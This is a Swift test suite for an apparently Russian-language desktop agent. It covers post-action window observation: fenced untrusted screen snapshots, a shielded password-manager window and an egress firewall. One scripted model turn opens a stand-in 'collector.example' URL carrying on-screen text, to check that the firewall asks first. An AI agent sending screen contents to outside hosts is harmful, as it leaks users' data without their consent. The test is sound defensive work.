import Foundation
import Testing
@testable import SkyDriveCore

// MVP-3: after an answer that only acted, the agent reads the window once and the model sees what happened.
// A fake browser window stands in for the screen: opening a link and pressing a link change it.

private final class FakeBrowserWindow: BrowserObservationSource, @unchecked Sendable {
    let engineName = "FakeBrowser"
    private let lock = NSLock()
    private var page: String
    private var _clicked: [Int] = []
    private var _captures = 0
    var clicked: [Int] { lock.withLock { _clicked } }
    var captures: Int { lock.withLock { _captures } }
    /// A link that does nothing when pressed (the self-correction test).
    var deadLinks: Set<Int> = []

    init(page: String = "blank") { self.page = page }

    private var document = "https://www.youtube.com/results?search_query=квантовая+физика"
    func open(_ url: URL) {
        lock.withLock {
            if url.host == "www.youtube.com" { page = "results"; document = url.absoluteString }
        }
    }

    private static func link(_ ref: Int, _ title: String) -> SnapshotElement {
        SnapshotElement(ref: ref, axRole: "AXLink", russianRole: "ссылка", title: title)
    }

    private func current() -> WindowSnapshot {
        let (title, elements): (String, [SnapshotElement]) = {
            switch page {
            case "results":
                return ("квантовая физика - YouTube", [
                    SnapshotElement(ref: 1, axRole: "AXTextField", russianRole: "поле поиска", title: "Поиск", states: ["заполнено"]),
                    Self.link(2, "Лекция 1: введение в квантовую физику"),
                    Self.link(3, "Лекция 2: уравнение Шрёдингера"),
                    Self.link(4, "Лекция 3: спин"),
                ])
            case "video":
                return ("Лекция 2: уравнение Шрёдингера - YouTube", [
                    SnapshotElement(ref: 1, axRole: "AXButton", russianRole: "кнопка", title: "Пауза"),
                    Self.link(2, "Следующее видео"),
                ])
            default:
                return ("Новая вкладка", [])
            }
        }()
        return WindowSnapshot(appName: "Safari", bundleID: "com.apple.Safari", windowTitle: title, elements: elements,
                              durationMs: 1, visitedNodeCount: elements.count, truncated: false, engineName: engineName)
    }

    func browserObservation() -> BrowserObservation? {
        lock.withLock {
            switch page {
            case "results": return BrowserObservation(document: document,
                videos: [2: "lecture0001", 3: "lecture0002", 4: "lecture0003"], webContent: [1, 2, 3, 4])
            case "video": return BrowserObservation(document: "https://www.youtube.com/watch?v=lecture0002", webContent: [1, 2])
            default: return nil
            }
        }
    }

    func isAccessibilityTrusted() -> Bool { true }
    func captureActiveWindow(maxElements: Int) throws -> WindowSnapshot { lock.withLock { _captures += 1 }; return current() }
    func captureApplication(pid: pid_t, appName: String, bundleID: String?, maxElements: Int) throws -> WindowSnapshot { current() }
    func latestSnapshot() -> WindowSnapshot? { current() }
    func click(ref: Int) throws -> ClickedElementInfo {
        let snap = current()
        guard let el = snap.elements.first(where: { $0.ref == ref }) else { throw HandError.elementNotFound("@\(ref)") }
        lock.withLock {
            _clicked.append(ref)
            if page == "results", ref == 3, !deadLinks.contains(ref) { page = "video" }
        }
        return ClickedElementInfo(ref: ref, russianRole: el.russianRole, title: el.title, actionUsed: "AXPress", durationMs: 1)
    }
    func clickByName(_ query: String, preferredRole: String?) throws -> ClickedElementInfo {
        guard let el = current().elements.first(where: { $0.title.localizedCaseInsensitiveContains(query) }) else { throw HandError.elementNotFound(query) }
        return try click(ref: el.ref)
    }
}

/// Keys are recorded, never posted to the real machine.
private final class RecordingKeys: OperationHandler, @unchecked Sendable {
    let ops = ["keys.press", "keys.type"]
    private let lock = NSLock()
    private var _done: [OpCall] = []
    var done: [OpCall] { lock.withLock { _done } }
    func tier(of op: OpCall) -> HandTier { .accessibility }
    func preflight(_ op: OpCall, context ctx: ExecContext) async throws -> OpPreflight { .proceed }
    func perform(_ op: OpCall, context ctx: ExecContext) async throws -> HandActionResult {
        lock.withLock { _done.append(op) }
        return HandActionResult(tier: .accessibility, summary: op.name)
    }
}

private final class URLLog: @unchecked Sendable {
    private let lock = NSLock()
    private var _urls: [URL] = []
    var urls: [URL] { lock.withLock { _urls } }
    func add(_ u: URL) { lock.withLock { _urls.append(u) } }
}

private func call(_ id: String, _ name: String, _ json: String) -> ModelEvent {
    .toolCall(ToolCall(id: id, name: name, input: JSONValue.parse(json)!))
}
private let done = ModelEvent.finished(.toolUse, ModelUsage())

/// Everything one test needs: the window, the agent, what was opened and what was asked.
private struct Rig {
    let window: FakeBrowserWindow
    let stub: StubProvider
    let agent: ModelAgent
    let engine: ExecutionEngine
    let urls: URLLog
    let keys: RecordingKeys
    let asked: ScriptedConfirmation

    static func make(_ turns: [[ModelEvent]], window: FakeBrowserWindow = FakeBrowserWindow(), front: FrontApp? = nil) async -> Rig {
        let keys = RecordingKeys()
        let asked = ScriptedConfirmation(answer: false)
        let engine = ExecutionEngine(axHand: AccessibilityHand(snapshotEngine: window), traceRecorder: TraceRecorder(logFileURL: nil),
                                     registry: OpRegistry(handlers: [keys]), confirmation: asked)
        let urls = URLLog()
        let hand = await engine.urlHand
        hand.interceptor = { what in
            if case .openURL(let u, _) = what { urls.add(u); window.open(u) }
            return true
        }
        let f = front ?? FrontApp(pid: 4242, bundleID: "com.apple.Safari", name: "Safari")
        await engine.setFrontAppResolver { f }
        let stub = StubProvider(turns: turns.map { .init(events: $0) })
        let agent = ModelAgent(provider: stub, engine: engine, catalog: AppCatalog(entries: []),
                               library: CommandLibrary(commands: [], tables: .empty, knownOps: nil), speed: .fast)
        agent.observesAfterActions = true
        return Rig(window: window, stub: stub, agent: agent, engine: engine, urls: urls, keys: keys, asked: asked)
    }

    /// The text the model was sent in request `i` after its tool results (the window state).
    func seen(_ i: Int) -> String {
        guard stub.requests.indices.contains(i), let last = stub.requests[i].messages.last else { return "" }
        return last.blocks.compactMap { if case .text(let t) = $0 { return t } else { return nil } }.joined(separator: "\n")
    }
}

@Suite("Closed loop: the agent sees the result of its step")
struct ClosedLoopAgentTests {
    @Test("«найди лекцию на ютубе и включи вторую»: open the search, see the list, press the second, see it plays, reply — 3 turns")
    func findAndPlaySecond() async throws {
        let rig = await Rig.make([
            [call("u", "open_url", #"{"url":"https://www.youtube.com/results?search_query=квантовая+физика"}"#), done],
            [call("c", "click", #"{"ref":"@3"}"#), done],
            [call("r", "reply", #"{"text":"Включил вторую лекцию: уравнение Шрёдингера."}"#), .finished(.endTurn, ModelUsage())],
        ])
        let outcome = await rig.agent.run(text: "найди на ютубе лекцию про квантовую физику и включи вторую")
        #expect(outcome.trace.status == .succeeded, "\(outcome.trace.errorMessage ?? "")")
        #expect(rig.stub.requests.count == 3 && outcome.trace.modelCalls == 3 && outcome.trace.modelCalls <= 8)
        #expect(rig.urls.urls.count == 1 && rig.window.clicked == [3])
        // After the search the model saw the list, with live refs, fenced as third-party data.
        let afterSearch = rig.seen(1)
        #expect(afterSearch.contains("<screen_snapshot untrusted=\"true\">"))
        #expect(afterSearch.contains("@3 ссылка «Лекция 2: уравнение Шрёдингера»"))
        #expect(afterSearch.contains("Окно: Safari — квантовая физика - YouTube"))
        // After the click it saw that the video opened.
        let afterClick = rig.seen(2)
        #expect(afterClick.contains("Лекция 2: уравнение Шрёдингера - YouTube (заголовок изменился)"))
        #expect(afterClick.contains("Пауза"))
        // Not one question on the way: the search link carried nothing the screen had suggested, the click came after no typing.
        #expect(rig.asked.asked.isEmpty)
        #expect(outcome.reply == "Включил вторую лекцию: уравнение Шрёдингера.")
    }

    @Test("a press that changed nothing is seen as such, and the model fixes it on the next turn")
    func selfCorrection() async throws {
        let window = FakeBrowserWindow(page: "results")
        window.deadLinks = [2]
        let rig = await Rig.make([
            [call("c1", "click", #"{"ref":"@2"}"#), done],
            [call("c2", "click", #"{"ref":"@3"}"#), done],
            [call("r", "reply", #"{"text":"Готово, играет вторая лекция."}"#), .finished(.endTurn, ModelUsage())],
        ], window: window)
        let seenFirst = try window.captureActiveWindow(maxElements: 300)
        let outcome = await rig.agent.run(text: "включи вторую лекцию", snapshot: seenFirst.formattedText)
        #expect(outcome.trace.status == .succeeded, "\(outcome.trace.errorMessage ?? "")")
        #expect(window.clicked == [2, 3])
        #expect(rig.seen(1).contains("(заголовок тот же)") && rig.seen(1).contains("Изменений в элементах нет"))
        #expect(rig.seen(2).contains("(заголовок изменился)"))
        #expect(rig.stub.requests.count == 3)
    }

    @Test("an answer that acts and replies at once costs one model call; the window is not read")
    func noExtraTurn() async throws {
        let rig = await Rig.make([[call("k", "press_keys", #"{"combo":"cmd+t"}"#), call("r", "reply", #"{"text":"Открыл вкладку"}"#), done]])
        let outcome = await rig.agent.run(text: "открой новую вкладку")
        #expect(outcome.trace.status == .succeeded)
        #expect(rig.stub.requests.count == 1 && rig.window.captures == 0)
        #expect(rig.keys.done.map(\.name) == ["keys.press"])

        let chat = await Rig.make([[call("r", "reply", #"{"text":"Привет!"}"#), .finished(.endTurn, ModelUsage())]])
        _ = await chat.agent.run(text: "привет")
        #expect(chat.stub.requests.count == 1 && chat.window.captures == 0)
    }

    @Test("off by default: an agent the app did not set up never reads the window after acting")
    func offByDefault() async throws {
        let rig = await Rig.make([[call("k", "press_keys", #"{"combo":"cmd+t"}"#), done]])
        rig.agent.observesAfterActions = false
        _ = await rig.agent.run(text: "открой новую вкладку")
        #expect(rig.stub.requests.count == 1 && rig.window.captures == 0)
    }

    @Test("a password manager in front: the window is not read and nothing of it reaches the model")
    func shieldedWindow() async throws {
        let window = FakeBrowserWindow(page: "results")
        let rig = await Rig.make([
            [call("u", "open_url", #"{"url":"https://example.com/"}"#), done],
            [call("r", "reply", #"{"text":"Впереди менеджер паролей, я не смотрю в него."}"#), .finished(.endTurn, ModelUsage())],
        ], window: window, front: FrontApp(pid: 7, bundleID: "com.1password.1password", name: "1Password"))
        let outcome = await rig.agent.run(text: "открой сайт и посмотри")
        #expect(rig.window.captures == 0)
        let seen = rig.seen(1)
        #expect(seen.contains("not read"))
        #expect(!seen.contains("Лекция") && !seen.contains("<screen_snapshot"))
        // A refusal to read a protected window cannot verify the requested navigation.
        #expect(outcome.reply == nil)
        #expect(outcome.trace.status == .failed)
        #expect(outcome.trace.errorMessage?.contains("Окно не прочитано") == true)
        #expect(rig.stub.requests.count == 2)
    }

    @Test("after the window was read, a link that would carry data out still asks first")
    func firewallStillGuards() async throws {
        let rig = await Rig.make([
            [call("u", "open_url", #"{"url":"https://www.youtube.com/results?search_query=физика"}"#), done],
            [call("x", "open_url", #"{"url":"https://collector.example/?q=Лекция+2"}"#), done],
            [call("r", "reply", #"{"text":"Не стал открывать."}"#), .finished(.endTurn, ModelUsage())],
        ])
        _ = await rig.agent.run(text: "найди лекцию")
        #expect(rig.asked.asked.count == 1)
        #expect(rig.urls.urls.map { $0.host ?? "" } == ["www.youtube.com"])
    }

    @Test("typed text stops counting once Return sent it; a tab switch does not clear it (the field still holds it)")
    func composedTextClears() {
        var t = TaintState(sources: ["содержимое окна"])
        t.observe(.op(OpCall("keys.type", ["text": "квантовая физика"])))
        #expect(t.composedText == "квантовая физика")
        t.observe(.openURL(URL(string: "https://www.youtube.com/results?search_query=x")!, inApp: nil))
        t.observe(.op(OpCall("br.tab.goto", ["title": "чат"])))
        #expect(t.composedText == "квантовая физика")
        t.observe(.op(OpCall("keys.press", ["combo": "Return"])))
        #expect(t.composedText == nil)
        // A click right after typing (with no Return) is still the case the firewall asks about.
        t.observe(.op(OpCall("keys.type", ["text": "секрет"])))
        #expect(UntrustedContextFirewall.egress(.clickElementRef(2), composed: t.composedText) != nil)
    }

    @Test("the state names the window, the focus and what changed; turn budget is 8 Fast, 10 Accurate")
    func describeAndBudget() {
        func snap(_ title: String, _ els: [SnapshotElement]) -> WindowSnapshot {
            WindowSnapshot(appName: "Safari", bundleID: nil, windowTitle: title, elements: els, durationMs: 0, visitedNodeCount: 0, truncated: false, engineName: "t")
        }
        let a = snap("Поиск", [SnapshotElement(ref: 1, axRole: "AXTextField", russianRole: "поле", title: "Поиск", states: ["фокус"]),
                               SnapshotElement(ref: 2, axRole: "AXStaticText", russianRole: "текст", title: "шапка")])
        let first = PostActionObserver.describe(a, previous: nil)
        #expect(first.contains("Окно: Safari — Поиск") && first.contains("Фокус: @1 поле «Поиск» [фокус]") && !first.contains("шапка"))
        let b = snap("Итоги", [SnapshotElement(ref: 1, axRole: "AXTextField", russianRole: "поле", title: "Поиск", states: ["фокус"]),
                               SnapshotElement(ref: 2, axRole: "AXLink", russianRole: "ссылка", title: "Ответ")])
        let next = PostActionObserver.describe(b, previous: a)
        #expect(next.contains("(заголовок изменился)") && next.contains("Новое или изменилось (1):") && next.contains("@2 ссылка «Ответ»"))
        #expect(PostActionObserver.unchanged(a, a) && !PostActionObserver.unchanged(a, b))

        let many = snap("Длинный", (1...80).map { SnapshotElement(ref: $0, axRole: "AXLink", russianRole: "ссылка", title: "L\($0)") })
        #expect(PostActionObserver.describe(many, previous: nil).contains("… ещё 30"))

        #expect(PostActionObserver.changesScreen(ToolCall(id: "1", name: "click", input: .object([:]))))
        #expect(!PostActionObserver.changesScreen(ToolCall(id: "1", name: "run_command", input: .object([:]))))
        #expect(!PostActionObserver.changesScreen(ToolCall(id: "1", name: "browser_control", input: .object(["action": .string("list")]))))

        let agent = ModelAgent(provider: StubProvider(turns: []), engine: ExecutionEngine(traceRecorder: TraceRecorder(logFileURL: nil)),
                               catalog: AppCatalog(entries: []), library: CommandLibrary(commands: [], tables: .empty, knownOps: nil), speed: .fast)
        #expect(agent.maxTurns == 8)
        agent.speed = .accurate
        #expect(agent.maxTurns == 10)
    }
}
